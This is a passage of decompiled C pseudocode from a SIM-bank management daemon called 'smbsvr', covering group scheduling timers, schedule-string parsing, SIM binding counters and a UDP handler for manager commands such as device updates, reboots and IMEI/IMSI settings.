                       "scheduler start crycle mode");
      }
      else {
        uVar1 = _create_timer(60000,local_1c,activing_group,"activing_group");
        local_1c[3] = uVar1;
        uVar1 = _create_timer(1800000,local_1c,group_sch_check,"group_sch_check");
        local_1c[5] = uVar1;
        start_timer(local_1c[5],0xffffffff);
        group_sch_set(local_1c,1);
        if (*(char *)((int)local_1c + 0x1d) != '\0') {
          scheduler(local_1c[1]);
        }
      }
    }
  }
  return local_1c;
}



/* FUNCTION group_sch_add @ 0804c729 */

void group_sch_add(undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                  undefined4 param_5,undefined4 param_6)

{
  undefined4 *puVar1;
  
  puVar1 = malloc(0x14);
  if (puVar1 == (undefined4 *)0x0) {
    logsyserr(0,"group_sch_add","group.c",0xdb);
  }
  else {
    *puVar1 = 0;
    puVar1[1] = 0;
    puVar1[2] = 0;
    puVar1[3] = 0;
    puVar1[4] = 0;
    *puVar1 = param_2;
    puVar1[1] = param_3;
    puVar1[3] = param_4;
    puVar1[2] = param_5;
    puVar1[4] = param_6;
    dlog(0,"group_sch_add","group.c",0xe6,"group%d add sch: day%d %02d:%02d-%02d:%02d",*param_1,
         *puVar1,puVar1[1],puVar1[3],puVar1[2],puVar1[4]);
    datalist_append(param_1[0xb],puVar1);
  }
  return;
}



/* FUNCTION group_sch_destroy @ 0804c844 */

void group_sch_destroy(int param_1)

{
  void *__ptr;
  int local_c;
  
  local_c = datalist_first(*(undefined4 *)(param_1 + 0x2c));
  while( true ) {
    if (local_c == 0) {
      return;
    }
    __ptr = (void *)datalist_itdata(local_c);
    if (__ptr == (void *)0x0) break;
    local_c = datalist_next(local_c);
    datalist_remove_data(*(undefined4 *)(param_1 + 0x2c),__ptr);
    free(__ptr);
  }
  return;
}



/* FUNCTION group_schedule_parser @ 0804c8a7 */

void group_schedule_parser(undefined4 param_1,char *param_2)

{
  int local_24;
  int local_20;
  int local_1c;
  int local_18;
  int local_14;
  char *local_10;
  
  if (param_2 != (char *)0x0) {
    group_sch_destroy(param_1);
    local_10 = strchr(param_2,0x3b);
    while (local_10 != (char *)0x0) {
      sscanf(param_2,"%d)%d:%d-%d:%d",&local_14,&local_18,&local_1c,&local_20,&local_24);
      group_sch_add(param_1,local_14,local_18,local_1c,local_20,local_24);
      param_2 = local_10 + 1;
      local_10 = strchr(param_2,0x3b);
    }
  }
  return;
}



/* FUNCTION sim_activing @ 0804c973 */

void sim_activing(int param_1,uint param_2)

{
  int iVar1;
  int local_10;
  
  for (local_10 = datalist_first(*(undefined4 *)(param_1 + 0x1c)); local_10 != 0;
      local_10 = datalist_next(local_10)) {
    iVar1 = datalist_itdata(local_10);
    if (*(ushort *)(iVar1 + 0x20) == param_2) {
      *(undefined4 *)(iVar1 + 0x5c) = 0;
      stop_timer(*(undefined4 *)(iVar1 + 0x18));
      send_sys_state(*(undefined4 *)(param_1 + 0x2c),*(undefined2 *)(iVar1 + 0x20),
                     *(undefined4 *)(iVar1 + 0x1c),0,"SIM sleep 0");
    }
  }
  return;
}



/* FUNCTION create_group @ 0804ca13 */

int * create_group(undefined4 param_1,undefined1 param_2,int param_3,int param_4,int param_5,
                  undefined4 param_6)

{
  int iVar1;
  int *local_1c;
  
  local_1c = *(int **)(groups + param_3 * 4);
  if ((local_1c == (int *)0x0) || (*local_1c != param_3)) {
    iVar1 = group_create(param_1,param_2,param_3,param_4,param_5,param_6);
    if (iVar1 != 0) {
      register_group(param_3,iVar1);
    }
    local_1c = (int *)0x0;
  }
  else {
    local_1c[8] = param_5;
    local_1c[9] = param_4;
    *(undefined1 *)(local_1c + 10) = param_2;
    stop_timer(local_1c[4]);
    sim_activing(param_1,param_3);
    if ((char)local_1c[10] == '\0') {
      *(undefined1 *)((int)local_1c + 0x1d) = 1;
      set_timer_interval(local_1c[2],param_4 * 1000);
      if (local_1c[3] != 0) {
        stop_timer(local_1c[3]);
      }
      if (local_1c[5] != 0) {
        stop_timer(local_1c[5]);
      }
      group_mission_expiry2(local_1c,0);
      scheduler(local_1c[1]);
    }
    else {
      group_schedule_parser(local_1c,param_6);
      if (local_1c[3] == 0) {
        iVar1 = _create_timer(60000,local_1c,activing_group,"activing_group");
        local_1c[3] = iVar1;
      }
      else {
        stop_timer(local_1c[3]);
      }
      if (local_1c[5] == 0) {
        iVar1 = _create_timer(1800000,local_1c,group_sch_check,"group_sch_check");
        local_1c[5] = iVar1;
      }
      else {
        stop_timer(local_1c[5]);
      }
      start_timer(local_1c[5],0xffffffff);
      group_mission_expiry2(local_1c,0);
      if (*(char *)((int)local_1c + 0x1d) != '\0') {
        scheduler(local_1c[1]);
      }
    }
  }
  return local_1c;
}



/* FUNCTION group_destory @ 0804cc48 */

void group_destory(undefined4 *param_1)

{
  unregister_group(*param_1);
  destroy_timer(param_1[2]);
  if (param_1[3] != 0) {
    destroy_timer(param_1[3]);
  }
  if (param_1[5] != 0) {
    destroy_timer(param_1[5]);
  }
  if (param_1[4] != 0) {
    destroy_timer(param_1[4]);
  }
  free(param_1);
  return;
}



/* FUNCTION group_schedule_update @ 0804ccbe */

void group_schedule_update
               (undefined4 param_1,char param_2,ushort param_3,undefined4 param_4,undefined4 param_5
               ,undefined4 param_6)

{
  dlog(0,"group_schedule_update","group.c",0x14d,
       "group scheduler update: gid=%d sch_type=%d work_int=%d sleep_int=%d %s",param_2,param_3,
       param_4,param_5,param_6);
  if (param_2 != '\0') {
    create_group(param_1,param_3 & 0xff,param_2,param_4,param_5,param_6);
  }
  return;
}



/* FUNCTION group_schedule_ctl @ 0804cd64 */

void group_schedule_ctl(int param_1,uint param_2,char param_3,uint param_4)

{
  uint *puVar1;
  
  puVar1 = *(uint **)(groups + (param_2 & 0xffff) * 4);
  if ((puVar1 != (uint *)0x0) && (*puVar1 == (param_2 & 0xffff))) {
    puVar1[6] = param_4;
    *(char *)(puVar1 + 7) = param_3;
    *(undefined1 *)((int)puVar1 + 0x1d) = 0;
    group_mission_expiry2(puVar1,0);
    checkpoint(0,"group_schedule_ctl","group.c",0x15e);
    send_sys_state(*(undefined4 *)(param_1 + 0x2c),*puVar1 & 0xffff,0,0,"group stop");
    if (param_3 == '\x01') {
      if (param_4 == 0) {
        group_sch_restart(puVar1);
      }
      else {
        set_timer_interval(puVar1[4],param_4 * 1000);
        start_timer(puVar1[4],0xffffffff);
      }
    }
  }
  return;
}



/* FUNCTION group_sch_restart @ 0804ce77 */

void group_sch_restart(uint *param_1)

{
  stop_timer(param_1[4]);
  *(undefined1 *)(param_1 + 7) = 0;
  group_mission_expiry2(param_1,0);
  checkpoint(0,"group_sch_restart","group.c",0x171);
  send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,"group restart");
  if (*(char *)((int)param_1 + 0x1d) != '\0') {
    scheduler(param_1[1]);
  }
  return;
}



/* FUNCTION group_sch_set @ 0804cf1a */

void group_sch_set(uint *param_1,int param_2)

{
  int iVar1;
  char local_ac [128];
  time_t local_2c;
  int local_28;
  tm *local_24;
  int *local_20;
  uint local_1c;
  uint *local_18;
  int local_14;
  
  local_2c = time((time_t *)0x0);
  local_24 = localtime(&local_2c);
  dlog(0,"group_sch_set","group.c",400,
       "group%d l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d",*param_1,local_24->tm_wday,
       local_24->tm_hour,local_24->tm_min);
  local_28 = datalist_first(param_1[0xb]);
  do {
    if (local_28 == 0) {
      *(undefined1 *)((int)param_1 + 0x1d) = 0;
      local_28 = datalist_first(param_1[0xb]);
      do {
        if (local_28 == 0) {
          return;
        }
        local_18 = (uint *)datalist_itdata(local_28);
        local_14 = 0;
        if (*local_18 == local_24->tm_wday) {
          if ((uint)local_24->tm_hour < local_18[1]) {
            local_14 = (local_18[1] - local_24->tm_hour) * 0xe10 + local_18[3] * 0x3c +
                       (0x3c - local_24->tm_min) * 0x3c + -0xe10;
            stop_timer(param_1[3]);
            set_timer_interval(param_1[3],local_14 * 1000);
            start_timer(param_1[3],0xffffffff);
            if (param_2 != 0) {
              sprintf(local_ac,"next schedule %02d:%02d-%02d:%02d wait %d",local_18[1],local_18[3],
                      local_18[2],local_18[4],local_14);
              send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,local_ac);
            }
            dlog(0,"group_sch_set","group.c",0x1d0,
                 "group%d inactive l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d waiting_int=%d"
                 ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_18,
                 local_18[1],local_18[3],local_18[2],local_18[4],local_14);
            return;
          }
          if ((local_24->tm_hour == local_18[1]) && ((uint)local_24->tm_min < local_18[3])) {
            local_14 = (local_18[3] - local_24->tm_min) * 0x3c;
            stop_timer(param_1[3]);
            set_timer_interval(param_1[3],local_14 * 1000);
            start_timer(param_1[3],0xffffffff);
            if (param_2 != 0) {
              sprintf(local_ac,"next schedule %02d:%02d-%02d:%02d wait %d",local_18[1],local_18[3],
                      local_18[2],local_18[4],local_14);
              send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,local_ac);
            }
            dlog(0,"group_sch_set","group.c",0x1d9,
                 "group%d inactive l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d waiting_int=%d"
                 ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_18,
                 local_18[1],local_18[3],local_18[2],local_18[4],local_14);
            return;
          }
        }
        else if ((uint)local_24->tm_wday < *local_18) {
          local_14 = local_18[1] * 0xe10 + local_18[3] * 0x3c +
                     (*local_18 - local_24->tm_wday) * 0x15180 + -0x15180 +
                     (0x3c - local_24->tm_min) * 0x3c + (0x17 - local_24->tm_hour) * 0xe10;
          stop_timer(param_1[3]);
          set_timer_interval(param_1[3],local_14 * 1000);
          start_timer(param_1[3],0xffffffff);
          if (param_2 != 0) {
            sprintf(local_ac,"next schedule %02d:%02d-%02d:%02d wait %d",local_18[1],local_18[3],
                    local_18[2],local_18[4],local_14);
            send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,local_ac);
          }
          dlog(0,"group_sch_set","group.c",0x1e5,
               "group%d inactive l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d waiting_int=%d"
               ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_18,local_18[1],
               local_18[3],local_18[2],local_18[4],local_14);
          return;
        }
        local_28 = datalist_next(local_28);
      } while( true );
    }
    local_20 = (int *)datalist_itdata(local_28);
    if (*local_20 == local_24->tm_wday) {
      local_1c = 0;
      if (((local_20[1] != local_20[2]) && (local_24->tm_hour == local_20[1])) &&
         ((uint)local_20[3] <= (uint)local_24->tm_min)) {
        *(undefined1 *)((int)param_1 + 0x1d) = 1;
        stop_timer(param_1[2]);
        local_1c = ((local_20[2] - local_24->tm_hour) * 0xe10 + local_20[4] * 0x3c +
                   (0x3c - local_24->tm_min) * 0x3c) - 0xe10;
        set_timer_interval(param_1[2],local_1c * 1000);
        param_1[9] = local_1c;
        start_timer(param_1[2],0xffffffff);
        if (param_2 != 0) {
          send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,"scheduler start")
          ;
          sprintf(local_ac,"schedule %02d:%02d-%02d:%02d work %d",local_20[1],local_20[3],
                  local_20[2],local_20[4],local_1c);
          send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,local_ac);
        }
        dlog(0,"group_sch_set","group.c",0x19d,
             "group%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d"
             ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,local_20[1],
             local_20[3],local_20[2],local_20[4],local_1c);
        return;
      }
      if (((local_20[1] != local_20[2]) && (local_24->tm_hour == local_20[2])) &&
         ((uint)local_24->tm_min < (uint)local_20[4])) {
        *(undefined1 *)((int)param_1 + 0x1d) = 1;
        stop_timer(param_1[2]);
        iVar1 = local_20[4] - local_24->tm_min;
        local_1c = iVar1 * 0x3c;
        set_timer_interval(param_1[2],iVar1 * 60000);
        param_1[9] = local_1c;
        start_timer(param_1[2],0xffffffff);
        if (param_2 != 0) {
          send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,"scheduler start")
          ;
          sprintf(local_ac,"schedule %02d:%02d-%02d:%02d work %d",local_20[1],local_20[3],
                  local_20[2],local_20[4],local_1c);
          send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,local_ac);
        }
        dlog(0,"group_sch_set","group.c",0x1a8,
             "group%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d"
             ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,local_20[1],
             local_20[3],local_20[2],local_20[4],local_1c);
        return;
      }
      if (((local_20[1] != local_20[2]) && ((uint)local_20[1] < (uint)local_24->tm_hour)) &&
         ((uint)local_24->tm_hour < (uint)local_20[2])) {
        *(undefined1 *)((int)param_1 + 0x1d) = 1;
        stop_timer(param_1[2]);
        local_1c = ((local_20[2] - local_24->tm_hour) * 0xe10 + local_20[4] * 0x3c +
                   (0x3c - local_24->tm_min) * 0x3c) - 0xe10;
        set_timer_interval(param_1[2],local_1c * 1000);
        param_1[9] = local_1c;
        start_timer(param_1[2],0xffffffff);
        if (param_2 != 0) {
          send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,"scheduler start")
          ;
          sprintf(local_ac,"schedule %02d:%02d-%02d:%02d work %d",local_20[1],local_20[3],
                  local_20[2],local_20[4],local_1c);
          send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,local_ac);
        }
        dlog(0,"group_sch_set","group.c",0x1b3,
             "group%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d"
             ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,local_20[1],
             local_20[3],local_20[2],local_20[4],local_1c);
        return;
      }
      if ((((local_20[1] == local_20[2]) && (local_24->tm_hour == local_20[1])) &&
          ((uint)local_20[3] <= (uint)local_24->tm_min)) &&
         ((uint)local_24->tm_min < (uint)local_20[4])) {
        *(undefined1 *)((int)param_1 + 0x1d) = 1;
        stop_timer(param_1[2]);
        iVar1 = local_20[4] - local_24->tm_min;
        local_1c = iVar1 * 0x3c;
        set_timer_interval(param_1[2],iVar1 * 60000);
        param_1[9] = local_1c;
        start_timer(param_1[2],0xffffffff);
        if (param_2 != 0) {
          send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,"scheduler start")
          ;
          sprintf(local_ac,"schedule %02d:%02d-%02d:%02d work %d",local_20[1],local_20[3],
                  local_20[2],local_20[4],local_1c);
          send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,local_ac);
        }
        dlog(0,"group_sch_set","group.c",0x1be,
             "group%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d"
             ,*param_1,local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,local_20[1],
             local_20[3],local_20[2],local_20[4],local_1c);
        return;
      }
    }
    local_28 = datalist_next(local_28);
  } while( true );
}



/* FUNCTION group_sch_check @ 0804df5f */

void group_sch_check(int param_1)

{
  stop_timer(*(undefined4 *)(param_1 + 0x14));
  group_sch_set(param_1,0);
  start_timer(*(undefined4 *)(param_1 + 0x14),0xffffffff);
  return;
}



/* FUNCTION sim_min_binding_in_group @ 0804df9e */

uint sim_min_binding_in_group(int param_1,short param_2)

{
  int iVar1;
  int local_10;
  uint local_c;
  
  local_c = 0xffffffff;
  for (local_10 = datalist_first(*(undefined4 *)(param_1 + 0x1c)); local_10 != 0;
      local_10 = datalist_next(local_10)) {
    iVar1 = datalist_itdata(local_10);
    if (*(short *)(iVar1 + 0x20) == param_2) {
      if (local_c == 0xffffffff) {
        local_c = *(uint *)(iVar1 + 0x8c);
      }
      else if (*(uint *)(iVar1 + 0x8c) <= local_c) {
        local_c = *(uint *)(iVar1 + 0x8c);
      }
    }
  }
  if (local_c == 0xffffffff) {
    local_c = 0;
  }
  return local_c;
}



/* FUNCTION clear_sim_binding_count @ 0804e036 */

void clear_sim_binding_count(int param_1,short param_2)

{
  int iVar1;
  int local_c;
  
  for (local_c = datalist_first(*(undefined4 *)(param_1 + 0x1c)); local_c != 0;
      local_c = datalist_next(local_c)) {
    iVar1 = datalist_itdata(local_c);
    if (*(short *)(iVar1 + 0x20) == param_2) {
      *(undefined4 *)(iVar1 + 0x8c) = 0;
    }
  }
  return;
}



/* FUNCTION auto_reset_sim_binding_count @ 0804e094 */

void auto_reset_sim_binding_count(int param_1,short param_2)

{
  int iVar1;
  int local_14;
  uint local_10;
  uint local_c;
  
  local_10 = 0;
  local_c = 0xffffffff;
  for (local_14 = datalist_first(*(undefined4 *)(param_1 + 0x1c)); local_14 != 0;
      local_14 = datalist_next(local_14)) {
    iVar1 = datalist_itdata(local_14);
    if (*(short *)(iVar1 + 0x20) == param_2) {
      if (local_10 <= *(uint *)(iVar1 + 0x8c)) {
        local_10 = *(uint *)(iVar1 + 0x8c);
      }
      if (local_c == 0xffffffff) {
        local_c = *(uint *)(iVar1 + 0x8c);
      }
      else if (*(uint *)(iVar1 + 0x8c) <= local_c) {
        local_c = *(uint *)(iVar1 + 0x8c);
      }
    }
  }
  if (((int)local_c < (int)local_10) && (5 < (int)(local_10 - local_c))) {
    clear_sim_binding_count(param_1,param_2);
  }
  return;
}



/* FUNCTION main @ 0804e16c */

undefined4 main(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int *piVar2;
  char *param1;
  timeval local_1c;
  int local_14;
  undefined4 *puStack_10;
  
  puStack_10 = &param_1;
  signal(0x11,(__sighandler_t)0x1);
  signal(0xd,(__sighandler_t)0x1);
  app_init(param_1,param_2,&options,"smbsvr");
  gettimeofday(&local_1c,(__timezone_ptr_t)0x0);
  srandom(local_1c.tv_usec ^ local_1c.tv_sec);
  local_14 = app_getopt("daemon",0);
  if ((local_14 == 0) || (iVar1 = kdaemon(1,0), -1 < iVar1)) {
    groups_init();
    svr_create();
    app_run();
    return 0;
  }
  piVar2 = __errno_location();
  param1 = strerror(*piVar2);
  printf("Set Daemon Error:%s\n",param1);
  return 0xffffffff;
}



/* FUNCTION manager_callback @ 0804e26c */

void manager_callback(undefined4 param_1,uint param_2,int param_3)

{
  bool bVar1;
  int *piVar2;
  undefined1 local_820 [2048];
  sockaddr local_20;
  socklen_t local_10;
  int local_c;
  ssize_t local_8;
  
  if ((param_2 & 1) != 0) {
    local_c = 0;
    memset(local_820,0,0x800);
    local_20.sa_family = 0;
    local_20.sa_data[0] = '\0';
    local_20.sa_data[1] = '\0';
    local_20.sa_data[2] = '\0';
    local_20.sa_data[3] = '\0';
    local_20.sa_data[4] = '\0';
    local_20.sa_data[5] = '\0';
    local_20.sa_data[6] = '\0';
    local_20.sa_data[7] = '\0';
    local_20.sa_data[8] = '\0';
    local_20.sa_data[9] = '\0';
    local_20.sa_data[10] = '\0';
    local_20.sa_data[0xb] = '\0';
    local_20.sa_data[0xc] = '\0';
    local_20.sa_data[0xd] = '\0';
    local_10 = 0x10;
    do {
      local_8 = recvfrom(param_3,local_820,0x800,0,&local_20,&local_10);
      if (-1 < local_8) {
        handle_manager_msg(param_1,local_820,local_8);
        return;
      }
      piVar2 = __errno_location();
    } while ((*piVar2 == 0xb) && (bVar1 = local_c < 5, local_c = local_c + 1, bVar1));
    logsyserr(0,"manager_callback","manager.c",0x33);
  }
  return;
}



/* FUNCTION handle_manager_msg @ 0804e36b */

void handle_manager_msg(undefined4 *param_1,int *param_2,size_t param_3)

{
  int *piVar1;
  ssize_t sVar2;
  int local_7c;
  int local_78;
  int local_74;
  uint local_70;
  int local_6c;
  int local_68;
  int local_64;
  uint local_60;
  int local_5c;
  int local_58;
  undefined2 local_52;
  undefined2 local_50;
  char local_4d;
  int *local_4c;
  int local_48;
  int local_44;
  undefined1 local_3e;
  undefined1 local_3d;
  int local_3c;
  undefined1 local_36;
  undefined1 local_35;
  int *local_34;
  char local_30;
  char local_2f;
  char local_2e;
  char local_2d;
  int local_2c;
  int local_28;
  undefined1 local_23;
  undefined1 local_22;
  undefined1 local_21;
  int local_20;
  int local_1c;
  undefined1 local_17;
  undefined1 local_16;
  undefined1 local_15;
  int *local_14;
  
  local_4c = param_2;
  local_5c = *param_2;
  if (local_5c == 0x56781234) {
    local_4d = (char)param_2[1];
    piVar1 = param_2 + 2;
    if (local_4d == '\x03') {
      local_52 = (undefined2)*piVar1;
      local_3e = *(undefined1 *)((int)param_2 + 10);
      local_48 = param_2[3];
      local_44 = param_2[4];
      group_schedule_update(*param_1,(char)*piVar1,local_3e,local_48,local_44,param_2 + 5);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0x68,"send ack: %m");
      }
    }
    else if (local_4d == 'Q') {
      local_52 = (undefined2)*piVar1;
      local_3d = *(undefined1 *)((int)param_2 + 10);
      local_3c = param_2[3];
      group_schedule_ctl(*param_1,local_52,local_3d,local_3c);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0x7b,"send ack: %m");
      }
    }
    else if (local_4d == '\x01') {
      local_58 = *piVar1;
      local_52 = (undefined2)param_2[3];
      local_50 = *(undefined2 *)((int)param_2 + 0xe);
      local_36 = (undefined1)param_2[4];
      local_35 = *(undefined1 *)((int)param_2 + 0x12);
      local_6c = param_2[5];
      local_68 = param_2[6];
      local_64 = param_2[7];
      local_60 = (uint)*(uint3 *)(param_2 + 8);
      local_2c = param_2[9];
      if (-1 < local_2c) {
        local_2c = local_2c * 0x3c;
      }
      local_28 = param_2[10];
      if (local_28 < 1) {
        local_28 = 1;
      }
      local_30 = (char)param_2[0xb];
      local_2f = *(char *)((int)param_2 + 0x2d);
      local_2e = *(char *)((int)param_2 + 0x2e);
      local_2d = *(char *)((int)param_2 + 0x2f);
      local_34 = param_2 + 0xc;
      dev_update(*param_1,local_58,local_52,local_50,0,local_36,&local_6c,local_35,local_2c,local_28
                 ,(int)local_30,(int)local_2f,(int)local_2e,(int)local_2d,local_34);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0xb9,"send ack: %m");
      }
    }
    else if (local_4d == '\x02') {
      local_58 = *piVar1;
      local_52 = (undefined2)param_2[3];
      local_23 = *(undefined1 *)((int)param_2 + 0xe);
      delete_dev(param_1,local_58,local_23);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",199,"send ack: %m");
      }
    }
    else if (local_4d == '(') {
      local_58 = *piVar1;
      local_22 = (undefined1)param_2[3];
      dev_disable(*param_1,local_58,local_22,0);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0xd2,"send ack: %m");
      }
    }
    else if (local_4d == ')') {
      local_58 = *piVar1;
      local_21 = (undefined1)param_2[3];
      dev_disable(*param_1,local_58,local_21,1);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0xde,"send ack: %m");
      }
    }
    else if (local_4d == '2') {
      local_20 = *piVar1;
      local_1c = param_2[3];
      fixed_binding(*param_1,local_20,local_1c);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0xe9,"send ack: %m");
      }
    }
    else if (local_4d == '\x06') {
      report_manager_state(param_1);
    }
    else if (local_4d == '\a') {
      local_58 = *piVar1;
      local_17 = (undefined1)param_2[3];
      machine_reboot(param_1,local_58,local_17);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0xf7,"send ack: %m");
      }
    }
    else if (local_4d == '\b') {
      local_58 = *piVar1;
      module_reboot(param_1,local_58);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0xfd,"send ack: %m");
      }
    }
    else if (local_4d == 'G') {
      local_58 = *piVar1;
      local_16 = (undefined1)param_2[3];
      dev_network_checking(*param_1,local_58,local_16);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0x107,"send ack: %m");
      }
    }
    else if (local_4d == 'I') {
      local_58 = *piVar1;
      dev_reset_call_limit(*param_1,local_58);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0x10c,"send ack: %m");
      }
    }
    else if (local_4d == 'P') {
      local_58 = *piVar1;
      sim_schedule_update(*param_1,local_58,param_2 + 3);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0x113,"send ack: %m");
      }
    }
    else if (local_4d == 'Z') {
      sVar2 = sendto(param_1[1],param_2,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0x116,"send ack: %m");
      }
    }
    else if (local_4d == 'J') {
      local_58 = *piVar1;
      local_15 = (undefined1)param_2[3];
      dev_activing(*param_1,local_58,local_15);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0x120,"send ack: %m");
      }
    }
    else if (local_4d == 'K') {
      local_58 = *piVar1;
      local_7c = param_2[3];
      local_78 = param_2[4];
      local_74 = param_2[5];
      local_70 = (uint)*(uint3 *)(param_2 + 6);
      local_14 = param_2 + 7;
      dev_imei_imsi(*param_1,local_58,&local_7c,local_14);
      sVar2 = sendto(param_1[1],local_4c,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (sVar2 < 0) {
        dlog(0,"handle_manager_msg","manager.c",0x130,"send ack: %m");
      }
    }
  }
  return;
}



/* FUNCTION sim_schedule_update @ 0804efc6 */

void sim_schedule_update(int param_1,int param_2,char *param_3)

{
  int local_68;
  int local_64;
  int local_54;
  int local_44;
  int local_40;
  int local_3c;
  int local_38;
  int local_34;
  int local_30;
  int local_2c;
  int local_28;
  int local_24;
  char *local_20;
  undefined1 local_19;
  int local_18;
  int local_14;
  
  local_28 = 0;
  local_19 = 0;
  if (param_3 != (char *)0x0) {
    local_28 = get_dev(param_1,param_2,1);
    if (local_28 != 0) {
      dev_sch_destroy(local_28);
      local_20 = strchr(param_3,0x3b);
      while (local_20 != (char *)0x0) {
        sscanf(param_3,"%d)%d:%d-%d:%d,%d,%d",&local_2c,&local_30,&local_34,&local_38,&local_3c,
               &local_40,&local_44);
        sim_sch_add(local_28,local_2c,local_30,local_34,local_38,local_3c,local_40,local_44);
        param_3 = local_20 + 1;
        local_20 = strchr(param_3,0x3b);
        local_19 = 1;
      }
      local_24 = get_sim_current_sch(local_28);
      if (local_24 == 0) {
        for (local_18 = datalist_first(*(undefined4 *)(param_1 + 0x1c)); local_18 != 0;
            local_18 = datalist_next(local_18)) {
          local_14 = datalist_itdata(local_18);
          if ((*(int *)(local_14 + 0x1c) == param_2) && (*(int *)(local_14 + 0x84) != 0)) {
            *(undefined4 *)(*(int *)(local_14 + 0x84) + 0x1c) = 0xffffffff;
            *(undefined4 *)(*(int *)(local_14 + 0x84) + 0x20) = 0xffffffff;
          }
        }
        if (*(int *)(local_28 + 0x20) == -1) {
          local_54 = -1;
        }
        else {
          local_54 = *(int *)(local_28 + 0x20) / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(param_1 + 0x2c),*(undefined4 *)(local_28 + 4),local_54,0xffffffff
                   ,0xffffffff,(int)*(char *)(local_28 + 0x18),(int)*(char *)(local_28 + 0x19),
                   (int)*(char *)(local_28 + 0x1a));
      }
      else {
        if (*(int *)(local_24 + 0x1c) == -1) {
          local_68 = -1;
        }
        else {
          local_68 = *(int *)(local_24 + 0x1c) / 0x3c;
        }
